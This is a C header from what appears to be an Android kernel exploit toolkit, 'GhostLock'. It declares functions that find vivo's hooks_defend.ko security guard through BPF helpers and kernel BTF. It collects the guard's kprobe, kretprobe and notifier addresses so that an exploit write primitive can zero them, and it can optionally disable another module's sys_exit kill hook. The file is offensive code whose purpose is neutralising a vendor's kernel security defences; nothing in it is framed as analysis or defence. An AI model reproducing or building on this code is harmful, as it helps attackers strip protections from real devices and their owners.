/* GhostLock — offset-free vivo hooks_defend.ko neutralisation planner.
 *
 * The guard is not addressed by any build-specific module offset.  A
 * fake-root worker uses the kernel's BPF kallsyms/probe-read helpers plus the
 * running kernel's own BTF to find the guard module's memory, enumerate its
 * registered kprobes in kprobe_table and its notifier in module_notify_list,
 * and return the exact 8-byte words the parent's write primitive must zero.
 *
 * No kernel text is modified.  The caller supplies the zero-write vehicle
 * through guard_driver.c's kernel_write_primitive (timer stage_write, a
 * GhostLock attack_write/pipe_rw adapter, or the QEMU test fixture) and may
 * re-verify every target through hd_verify_zero() after the writes land.
 */
#ifndef GHOSTLOCK_GUARD_HOOKS_DEFEND_H
#define GHOSTLOCK_GUARD_HOOKS_DEFEND_H

#include <stddef.h>
#include <stdint.h>

#ifdef __cplusplus
extern "C" {
#endif

#define HD_MAX_TARGETS 64
#define HD_WHAT_LEN 48
#define HD_ERR_LEN 192

/* Target classification for the load-gate fast path: the parent clears only
 * these through the exploit write primitive, then loads the vgo_helper module
 * to zero the remaining targets from kernel space. */
enum {
    HD_TGT_LOAD_GATE = 1u << 0,
};

struct hd_zero_target {
    uint64_t addr;
    char what[HD_WHAT_LEN];
    uint32_t flags;
};

struct hd_ranges {
    uint64_t base;
    uint64_t size;
};

struct hd_targets {
    int count;
    struct hd_zero_target v[HD_MAX_TARGETS];

    /* Discovery facts (for logs and evidence). */
    int btf_ok;
    int bpffd_ok;
    uint64_t modules_head;
    uint64_t kprobe_table;
    uint64_t module_notify_list;
    uint64_t pre_handler_kretprobe;
    uint64_t load_module_addr;
    int guard_ranges;
    struct hd_ranges range[8];

    int guard_kprobes;
    int guard_retprobes;
    int guard_notifiers;
    int tracepoints;
    uint64_t guard_text_base;
    uint64_t guard_text_size;
    uint64_t guard_data_base;
    uint64_t guard_data_size;

    /* BTF-derived kernel struct offsets actually used (no build constants). */
    uint32_t off_module_list;
    uint32_t off_module_name;
    uint32_t off_module_mem;
    uint32_t module_mem_elems;
    uint32_t module_mem_stride;
    uint32_t off_module_memory_base;
    uint32_t off_module_memory_size;
    /* Pre-6.2 struct module carries core_layout/init_layout instead of the
     * module_memory mem[] array; those layouts supply the same guard ranges. */
    int module_layout_legacy;
    uint32_t off_module_core_layout;
    uint32_t off_module_init_layout;
    uint32_t off_module_layout_base;
    uint32_t off_module_layout_size;
    uint32_t off_kprobe_hlist;
    uint32_t off_kprobe_list;
    uint32_t off_kprobe_addr;
    uint32_t off_kprobe_symbol_name;
    uint32_t off_kprobe_pre;
    uint32_t off_kprobe_post;
    uint32_t off_kretprobe_kp;
    uint32_t off_kretprobe_handler;
    uint32_t off_kretprobe_entry;
    uint32_t off_hlist_next;
    uint32_t off_list_next;
    uint32_t off_notifier_call;
    uint32_t off_notifier_next;
    uint32_t off_blocking_head;
    uint32_t off_tracepoint_funcs;
};

enum {
    HD_OPT_NONE = 0,
    /* Also clear __tracepoint_sys_exit.funcs (vr.ko's sys_exit kill hook);
     * independent of hooks_defend, used by the caller's option. */
    HD_OPT_TRACEPOINT_SYS_EXIT = 1u << 0,
    /* Log every kprobe_table node (QEMU diagnostics). */
    HD_OPT_LOG_ALL_PROBES = 1u << 1,
};

typedef void (*hd_log_fn)(void *opaque, const char *line);

struct hd_ctx {
    int map_fd;
    int prog_fd;
    void *btf;
    struct hd_targets layout_cache;
    hd_log_fn log_fn;
    void *log_opaque;
};

/* Decide whether auto mode should enable neutralisation for module_name
 * (normally "hooks_defend").  Returns 1 when the module is present and either
 * its bsp_security gate is armed or the gate state could not be read (fail
 * conservative), 0 when it is absent or demonstrably unarmed.  reason holds a
 * short human-readable explanation. */
int hd_auto_enable(const char *module_name, char *reason, size_t reason_len);

/* Load /sys/kernel/btf/vmlinux and the raw BPF syscall program.  Returns 0 on
 * success; on failure err holds the reason. */
int hd_open(struct hd_ctx *ctx, char *err, size_t errlen);

void hd_close(struct hd_ctx *ctx);

/* Install an optional line logger (one line per call, no trailing newline). */
void hd_set_log(struct hd_ctx *ctx, hd_log_fn fn, void *opaque);

/* Read 8 bytes from a kernel address through bpf_probe_read_kernel().  Returns
 * 0 on success, -1 on a read fault or transport error. */
int hd_read64(struct hd_ctx *ctx, uint64_t addr, uint64_t *val);

/* Resolve a kernel symbol through bpf_kallsyms_lookup_name().  Returns 0 on
 * success, the negative helper error (e.g. -EPERM, -ENOENT) otherwise. */
int hd_lookup(struct hd_ctx *ctx, const char *name, uint64_t *addr);

/* Discover the zero-write targets for a loaded guard module (module_name is
 * the struct module name, e.g. "hooks_defend").  Does not write anything. */
int hd_discover(struct hd_ctx *ctx, const char *module_name, unsigned options,
                struct hd_targets *out, char *err, size_t errlen);

/* Read every target back and require zero.  Logs each nonzero target; returns
 * 0 iff all are zero, -1 otherwise (count in *bad if non-NULL). */
int hd_verify_zero(struct hd_ctx *ctx, const struct hd_targets *targets,
                   int *bad);

#ifdef __cplusplus
}
#endif

#endif
